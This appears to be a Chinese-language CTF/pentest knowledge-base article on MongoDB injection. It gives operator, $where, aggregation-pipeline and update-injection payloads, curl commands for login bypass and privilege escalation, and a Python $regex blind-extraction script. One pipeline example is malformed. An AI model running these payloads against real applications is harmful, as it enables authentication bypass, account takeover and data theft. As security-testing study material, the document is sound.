---
title: MongoDB 注入深入：操作符、$where JS、$expr/聚合管道与更新注入提权
categories: ["web"]
topics: ["操作符注入与参数污染", "$where 的 JS 与 this 遍历", "$expr 与 $function(4.4+)", "聚合管道 $lookup/$unionWith/$out", "$rename/$set 更新注入", "ObjectId 与 $regex 盲注"]
signals: ["?id[$ne]=1 或 {\"$ne\":null}", "MongoError / CastError / BSONTypeError", "E11000 duplicate key error", "?id=1&id=2 被当成数组", "Cannot apply $rename modifier", "trailing characters 解析错误"]
load_when: 目标是 MongoDB（Node/Express/Mongoose、PHP mongodb 扩展、Python pymongo）或参数出现 `$` 操作符、方括号键名、数组转标量、JSON body 直接进查询时加载；LDAP/XPath 与概览见 web-nosql-ldap-injection.md。
---

# MongoDB 注入深入：从操作符到管道

> **适用版本**：MongoDB 3.6–8.0（`$expr` 3.6+、`$unionWith`/`$function`/`$accumulator` 4.4+）；Node 驱动 3.x–6.x
> **最后更新**：2026-12-06
> **覆盖**：操作符注入、`$where` JS 与 `this`、`$expr`/`$function`、聚合管道（`$lookup`/`$unionWith`/`$out`）、`$rename`/`$set` 提权、`$regex` 与时间盲注、ObjectId 语义
> **参考**：见文末「参考来源」

## 识别与 Triage

**第一信号**：参数名带方括号或 JSON 体直通查询层。

- `?id[$ne]=1`、`{"id":{"$ne":null}}`、`?id[$regex]=^a` —— 若后者让结果变化，就是操作符注入。
- 报错指纹：`MongoError: ...`、`CastError: Cast to ObjectId failed for value`、`BSONTypeError: Argument must be ...`、`E11000 duplicate key error collection`、`Unrecognized pipeline stage name`、`Cannot apply $rename modifier`。
- 行为信号：`?id=1&id=2` 返回两条（Express 的 `qs` 解析成数组 → 驱动转 `$in`）；把 `1` 改成 `1'` 报「trailing characters」说明是个 JSON 解析层。

```bash
# 1) 操作符是否生效（结果数量变化即命中）
curl -s "http://T/api/user?id[\$ne]=1" | head -c 200
curl -s -o /dev/null -w '%{size_download}\n' "http://T/api/user?id=1"
# 2) 数组转 $in
curl -s "http://T/api/user?id=1&id=2" | grep -o '"username"' | wc -l
# 3) JSON 体直通（把整个对象塞进查询）
curl -s -X POST -H 'Content-Type: application/json' -d '{"user":{"$ne":null},"pass":{"$ne":null}}' "http://T/api/login"
# 4) 报错指纹
curl -s "http://T/api/user?id=1'" | head -c 200
```

| 现象 | 含义 | 下一步 |
| --- | --- | --- |
| `id[$ne]=1` 返回多行 | 操作符注入成立 | 打 `$regex` 前缀枚举 |
| `{"$ne":null}` 登录成功 | 认证绕过 | 找 `$where`/字段名 |
| `Cast to ObjectId failed` | 值经 `ObjectId()` 转换 | 用 24 位 hex 试探，`$ne` 仍可用 |
| `E11000 duplicate key` | 写路径可达，唯一索引在那里 | 借错误回显字段值 |
| 「trailing characters」/`Unexpected token` | JSON 解析错误 | 后端在 `JSON.parse` 后直接查询 |
| `Unrecognized pipeline stage` | 注入点进了 `aggregate` | 试 `$lookup`/`$unionWith`/`$out` |
| 全部 200 但无差异 | 无回显 | 走 `$regex` 布尔盲注（§5） |

## 核心知识点

### 1. 请求怎么变成查询

| 入口形态 | 攻击者可控 | 结果 |
| --- | --- | --- |
| `User.findOne({name: req.query.name})` | 值类型（字符串→对象） | `$ne`/`$gt`/`$regex` 操作符注入 |
| `User.find(JSON.parse(req.body))` | 整个查询文档 | 任意操作符 + `$where` |
| `?id=1&id=2` | 数组 vs 标量 | 驱动把数组当 `$in: [...]` |
| `ObjectId(req.query.id)` | 24 位 hex | `CastError`；`{"$ne":null}` 仍可用 |
| 模板拼字符串进 `$where` | JS 源码 | 任意 JS 执行（读、延时、遍历 `this`） |

```javascript
{"$ne": null}                     // 不等于 null：绕过「字段必须有值」的校验
{"$gt": ""}                       // 大于空串：命中任意非空字符串
{"$regex": "^adm"}                // 前缀匹配，盲注主力
{"$exists": true}                 // 字段存在性（也可枚举字段名）
{"$in": ["admin","root"]}         // 数组注入的落点
{"$nin": [null]}                  // 排除 null
{"$or": [{}, {}]}                 // 恒真
```

### 2. `$where`：服务端 JS 与 `this`

`$where` 的值是 JavaScript，**在 mongod 里对每个候选文档执行**，`this` 即当前文档。

```javascript
{"$where": "this.password.length > 0"}
{"$where": "this.username === 'admin'"}
{"$where": "Object.keys(this).length > 3"}          // 猜字段数量
{"$where": "this.constructor.constructor('return 1')()"}   // 典型沙箱逃逸尝试（多数新版本已封）
{"$where": "for(var k in this){ if(k.length>5) return true }"}   // 字段名长度探测
```

要点：

- `$where` **不能**用索引，性能极差，很多生产实例直接禁用；`mongod --noscripting` 或 `security.javascriptEnabled=false` 会禁掉 `$where`/`$function`/`$accumulator`/`mapReduce`。
- 返回值必须能转布尔；`throw` 会让整个查询报错——报错回显可把值带进 `MongoError`。
- `this` 提供**字段名与值**，`Object.keys(this)` 是除 `$exists` 之外最快的结构泄露方式。
- 现代版本（4.4+）默认仍启用 JS，只在新装实例或加固实例关闭；先发一个 `{"$where":"1==1"}` 判断。
- **版本影响**：MongoDB 8.0 把 `$where`/`$function`/`$accumulator` 标记为**弃用（deprecated，不是移除）**，官方变更页同时写明 9.0 起撤销该弃用——所以「8.0 起 `$where` 没了」是误判；能否用只看 `javascriptEnabled`。

### 3. `$expr`、`$function` 与聚合管道

```javascript
// $expr：在查询里用聚合表达式比较字段（3.6+），可绕过「只能比常量」的限制
{"$expr": {"$gt": ["$password", ""]}}
{"$expr": {"$eq": [{"$substr": ["$password", 0, 1]}, "a"]}}   // 前缀盲注的省请求写法

// $function：4.4+，自定义 JS 聚合函数（需服务端 JS 开启）
{"$expr": {"$function": {"body": "function(p){return p==='admin'}", "args": ["$username"], "lang": "js"}}}
```

聚合管道一旦可控（`?pipeline=` 或 `$where` 之外的聚合注入点），攻击面比 `find` 大得多：

| 阶段 | 作用 | 注入价值 |
| --- | --- | --- |
| `$lookup` | 跨集合左连接 | 关联到 `users`/`secrets` 集合取数据 |
| `$unionWith` (4.4+) | 把另一集合的管道结果并进来 | 无需 `$lookup` 条件，直接合并任意集合 |
| `$group` + `$sum` | 聚合统计 | 借「分组数/计数」做布尔盲注 |
| `$addFields` | 增加计算字段 | 把 `$toUpper`/`$substr` 结果作为输出 |
| `$out` / `$merge` (4.4+) | **把管道结果写回集合** | 数据外带、覆盖管理员文档、写新集合 |

```javascript
{"$lookup": {"from": "users", "localField": "_id", "foreignField": "_id", "as": "u"}}
{"$unionWith": {"coll": "users", "pipeline": [{"$match": {}}, {"$project": {"password": 1}}]}}
{"$out": "leak"}          // 整个结果集落到 leak 集合，再正常接口读出来
{"$merge": {"into": "users", "whenMatched": "merge"}}   // 改现有文档
```

### 4. 更新注入：`$rename`、`$set` 与批量赋值

`update`/`findOneAndUpdate` 的第二个参数是**任意更新文档**，可控即等价于任意改字段：

```javascript
{"$set": {"role": "admin"}}                       // 提权最常见的一条
{"$rename": {"password": "pwd_bak"}}              // 把字段改名，登录逻辑读到 null → 绕过
{"$unset": {"2fa": ""}}                           // 删字段（关掉二次验证）
{"$setOnInsert": {"role": "admin"}}               // upsert 时注入
{"$inc": {"balance": 9999}}                       // 金额/计数
```

判读：`Cannot apply $rename modifier to non-existent field` 说明 `$rename` 被接受但字段名错；`$set` 静默成功时只能靠「再查一次」验证。注意 Mongo 的更新文档**不支持点号外的操作符混用**（`$set` 与 `$rename` 同文档会报 conflict）——一次只打一个。

### 5. `$regex` 布尔盲注

前缀枚举比逐字符比较省一半请求：先试 `^a`、`^b`…确定首字符，再 `^ab` 递推。

```javascript
{"username": "admin", "password": {"$regex": "^a"}}
{"$where": "this.password[0]==='a'"}      // 备用：$regex 被禁用时
{"$where": "this.password.length===32"}   // 长度
```

要点：`$regex` 是**前缀匹配**语义，`^` 不能省（否则变成包含）；被禁时退 `$where` 下标比较；`$regex` 里 `\d`/`\w` 可用于字符类加速，但每次请求只能判定一位。

### 6. 时间盲注

```javascript
{"$where": "sleep(3000) || true"}                       // 部分版本内置 sleep 可用（需实测）
{"$where": "if(this.password[0]==='a'){sleep(3000)}; true"}
{"$expr": {"$function": {"body": "function(){ return true }", "args": [], "lang": "js"}}}
```

服务端 JS 关闭时，时间通道退化为「构造重查询」（大 `$regex` 或无索引 `$where`），噪声大、易被超时掩盖——优先 `$regex` 布尔。

### 7. ObjectId、`$oid` 与类型混淆

ObjectId 是 12 字节：4 字节时间戳 + 5 字节随机 + 3 字节计数，字符串形式 24 hex。

- 时间戳部分可由 id 推出创建时间（排序/枚举别人数据时有用）。
- 客户端传 `{"$gt": ""}` 到 `ObjectId()` 会 `CastError`；但传 `{"$ne": null}` 常能过（驱动只对字符串做转换）。
- `{"_id": {"$oid": "..."}}` 是 **Extended JSON** 表示，出现在 `mongosh`/`mongoexport` 里；HTTP 层一般收裸 hex 字符串。
- `$type` 可筛类型：`{"password": {"$type": "string"}}`，用于确认字段是否存在且为字符串。

### 8. 代码层：`$where` 拼接与应用内查询

```javascript
// 危险：字符串拼进 $where（JS 注入）
db.users.find({ $where: `this.username === '${req.query.u}'` });
// 危险：整个 body 直通（操作符注入）
db.users.find(JSON.parse(req.body.filter));
// 危险：Mongoose 把对象当条件（mass assignment）
User.find({ username: req.query.username });
```

`mongosh` 侧的等价手操（拿 shell 后的枚举起点）：`db.runCommand({listCollections:1})`、`db.getCollectionNames()`、`db.version()`、`db.serverStatus()`、`db.adminCommand({getCmdLineOpts:1})`（多需 `root` 角色）。PHP 驱动注意 `MongoDB\Driver\Query` 只收 BSON，字符串拼 `$where` 同样致命。

### 9. 与其它注入面的分界

LDAP 过滤器、XPath、CouchDB 的 `_all_docs` 与传统 SQL 的对照见 `web-nosql-ldap-injection.md`；本文只负责 MongoDB 语义、管道与盲注脚本。

## 攻击链与解题流程

### Step 1 确认是 MongoDB 并找到可用入口

**目的**：判定后端是 MongoDB、哪个参数进了查询文档、操作符是否生效。
**命令**
```bash
for p in 'id[$ne]=1' 'id[$gt]=' 'id[$exists]=true' 'id=1&id=2'; do
  printf '%-20s ' "$p"; curl -s -o /tmp/o -w '%{http_code} %{size_download} ' "http://T/api/user?$p"; head -c 80 /tmp/o | tr -d '\n'; echo; done
```
**失败分支**
- 全部同一响应：`qs` 未开 `allowDots`/没解析，转 JSON body 入口。
- 报 `Cast to ObjectId failed`：值经 `ObjectId()`，改用 24 位 hex + `$ne`。
- 报 `trailing characters`：后端在 `JSON.parse`，把 payload 写成合法 JSON。

### Step 2 认证绕过

**目的**：用操作符让「用户名=admin 且密码=任意」等价于真。
**命令**
```bash
curl -s -X POST -H 'Content-Type: application/json' \
  -d '{"username":"admin","password":{"$ne":"x"}}' "http://T/api/login"
curl -s -X POST -H 'Content-Type: application/json' \
  -d '{"username":{"$ne":null},"password":{"$ne":null}}' "http://T/api/login"
```
**失败分支**
- 400 参数校验：字段名被白名单化，改打其它接口（搜索/分页/导出）。
- 密码做了 hash 比对（后端 `bcrypt.compare`）：`$ne` 无效，转「找重置/枚举」路径。
- 返回 `E11000`：说明走到了注册/更新，转 Step 5。

### Step 3 枚举字段与结构

**目的**：拿到文档的字段名，才能构造针对性的盲注条件。
**命令**
```javascript
{"$where": "Object.keys(this).length > 3"}
{"$where": "Object.keys(this).indexOf('password') >= 0"}
{"password": {"$exists": true}}
{"$where": "this.password.length === 32"}
```
**失败分支**
- `$where` 被禁用（`$where is not allowed`）：只用 `$exists`/`$type`/`$regex` 从外部猜字段。
- 字段名未知且无回显：用 `$exists` + 已知候选字典（`password`/`passwd`/`pwd`/`hash`）逐个试，一次请求一个。

### Step 4 取数：`$regex` 前缀盲注

**目的**：在无回显条件下逐字符拖出目标字段。
**命令**
```bash
for c in a b c 0 1; do printf '%s ' $c; curl -s -o /dev/null -w '%{size_download}\n' -G --data-urlencode "username=admin" --data-urlencode "password[\$regex]=^$c" "http://T/api/user"; done
```
**失败分支**
- 每个字符都「命中」：`$regex` 被当成包含匹配，确认前缀符号 `^` 是否被过滤。
- 请求太多被限速：先用 `^$`（空串）确认状态码基线，再按 0–9a–z 顺序试（大概率是 hex/小写）。
- 结果不稳定：同一请求发 3 次取众数。

### Step 5 提权或写库

**目的**：从读升级为改数据，拿到管理权限或外带数据。
**命令**
```javascript
{"$set": {"role": "admin"}}                                   // 改角色
{"$rename": {"password": "password_old"}}                     // 让登录读到 null
{"$unionWith": {"coll": "users"}, "$out": "public_leak"}      // 管道外带
```
**失败分支**
- `$set` 后功能仍不生效：读的是缓存/会话，需重新登录。
- `Cannot apply $update modifier`：驱动把第二个参数当替换文档，改 `findOneAndUpdate` 或补 `$set` 包装。
- `$out` 报权限：`readWrite` 角色才能建集合，转 `$merge` 到已有集合。

## 常见变体与绕过

| 变体 | 触发条件 | 要点 |
| --- | --- | --- |
| `$ne` 被过滤 | 后端递归清洗键名 | 换 `$gt`/`$gte`/`$exists`/`$nin` |
| 键名带 `$` 被拒 | 白名单只允许普通字段 | 改 `$where` 里的 `this`，或走 `$expr` |
| `$where` 被禁用 | `--noscripting` | `$regex` 前缀 + `$exists` 猜结构 |
| 参数被 `ObjectId()` 包 | `CastError` | 传 24 位 hex；或 `{"$ne":null}` 先行判断 |
| JSON body 被 schema 校验 | zod/joi 只收字符串 | 转 query string 的 `[]` 语法，或污染同名参数 |
| 数组转标量失效 | 驱动版本不同 | 显式 `ids[$in][]=1`、`ids[0]=1` |
| 返回 200 无差异 | 响应不反射结果 | 转 `$regex` 尺寸/状态盲注 |
| `$regex` 被转义 | 后端 `escapeRegExp` | 用 `$where` 下标比较，或 `$expr` + `$substr` |
| 聚合入口不可控 | 只有 `find` 可用 | `$lookup` 打不动，改 `$where`/更新注入 |
| `$out`/`$merge` 被限权 | 账号只有 `read` | 转 `$lookup` 关联取数 |

## 工具与脚本模板

### 依赖与版本

| 工具/库 | 版本 | 用途 | 备注 |
| --- | --- | --- | --- |
| python | 3.11+ | 盲注脚本 | 标准库 + requests |
| requests | 2.32.x | 会话与编码 | 键名含 `$` 用 `params={...}` 让库编码 |
| mongosh | 2.x | 落地后枚举 | `db.runCommand`/`db.getCollectionNames()` |

### 模板：`$regex` 前缀盲注 + `$where` 兜底（python）

```python
import string, sys, requests

BASE, USER = "http://T/api/user", "admin"
PARAM_USER, PARAM_PASS = "username", "password[$regex]"
ALPHABET = string.digits + string.ascii_lowercase + "-_"   # 先按 hex/小写假设
S = requests.Session()

def hit(prefix):
    r = S.get(BASE, params={PARAM_USER: USER, PARAM_PASS: "^" + prefix}, timeout=10)
    return r.status_code == 200 and '"username"' in r.text   # 按实际响应调整判据

def extract(maxlen=48):
    out = ""
    for _ in range(maxlen):
        for ch in ALPHABET:
            if hit(out + ch):
                out += ch
                print("\r" + out, end="", flush=True)
                break
        else:
            return out                      # 无字符命中 → 结束
    return out

if __name__ == "__main__":
    if not hit(""):
        sys.exit("基线不命中：检查判据/前缀符号是否被过滤")
    print("\nresult:", extract())
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 把 `$ne` 当 SQL 的 `<>` | 期望「A 不等于 B」，实际语义是「字段存在且不等于」 | 先跑 `{"$ne": null}` 看是否命中全部非 null 文档 |
| `$regex` 忘加 `^` | 每个字符都命中，误以为已拿到 | 先测 `^$`（空串）应为假，再测 `^a` |
| 判定用响应长度 | 页面有动态时间戳，长度抖动 | 用状态码 + 关键字，或取 3 次众数 |
| 以为 `$where` 一定可用 | 报 `$where is not allowed` | 发 `{"$where":"1==1"}` 先探 |
| 数组注入写成两遍同名参数 | 后端取最后一个 | 试 `id[]=1&id[]=2`、`id=1&id=2`、`id[$in][]=1` 三种 |
| ObjectId 直接传操作符 | `CastError` 中止请求 | 传 hex；用 `$ne` 时确保后端没先 `ObjectId()` |
| `$set` 与 `$rename` 同文档 | `conflict` 错误 | 一次只用一个更新操作符 |
| 更新成功但界面没变 | 会话/缓存未刷新 | 重新登录或换接口读 |
| `$out` 写成 `$out: {"$to": "x"}` | 语法错（`$out` 收字符串或 `{db,coll}`） | 用字符串形式先测通 |

## 进阶方向

- `$expr` + `$substr` 可把「逐字符盲注」压成「一次比较多位」（`$substrBytes` 取子串后与常量比），请求数能降一个数量级。
- 聚合管道入口（`?pipeline=`、GraphQL 的 filter 透传）比 `find` 更值钱：`$unionWith` 直接跨集合、`$out` 直接落地，值得单独做「管道可达性」探测清单。
- 服务端 JS 的开关检测应前置：`$where`→`$function`→`$accumulator` 三级降级探测，能判定 `javascriptEnabled` 与版本。
- 概览、LDAP/XPath、CouchDB 与参数污染见 `web-nosql-ldap-injection.md`；ORM/ODM 层的查询拼接（含 Sequelize/Mongoose 白名单）见 `web-orm-injection.md`；SQL 侧的盲注脚本结构可对照 `web-sqli.md`。

## 参考来源

1. MongoDB Manual — Query and Projection Operators（`$ne`/`$gt`/`$regex`/`$exists`）— https://www.mongodb.com/docs/manual/reference/operator/query/ （访问于 2026-12-06）
2. MongoDB Manual — `$where`（服务端 JS 与 `this`，性能与限制）— https://www.mongodb.com/docs/manual/reference/operator/query/where/ （访问于 2026-12-06）
3. MongoDB Manual — Server-side JavaScript（`--noscripting` 与 `javascriptEnabled` 对 `$where`/`$function` 的禁用）— https://www.mongodb.com/docs/manual/core/server-side-javascript/ （访问于 2026-12-06）
4. MongoDB Manual — `$function` 聚合表达式（4.4 新增，`body`/`args`/`lang`）— https://www.mongodb.com/docs/manual/reference/operator/aggregation/function/ （访问于 2026-12-06）
5. MongoDB Manual — `$unionWith` 与 `$out`/`$merge` 聚合阶段 — https://www.mongodb.com/docs/manual/reference/operator/aggregation/unionWith/ （访问于 2026-12-06）
6. MongoDB Manual — Update Operators（`$set`/`$rename`/`$setOnInsert`）— https://www.mongodb.com/docs/manual/reference/operator/update/ （访问于 2026-12-06）
7. OWASP WSTG — Testing for NoSQL Injection — https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/05.6-Testing_for_NoSQL_Injection （访问于 2026-12-06）
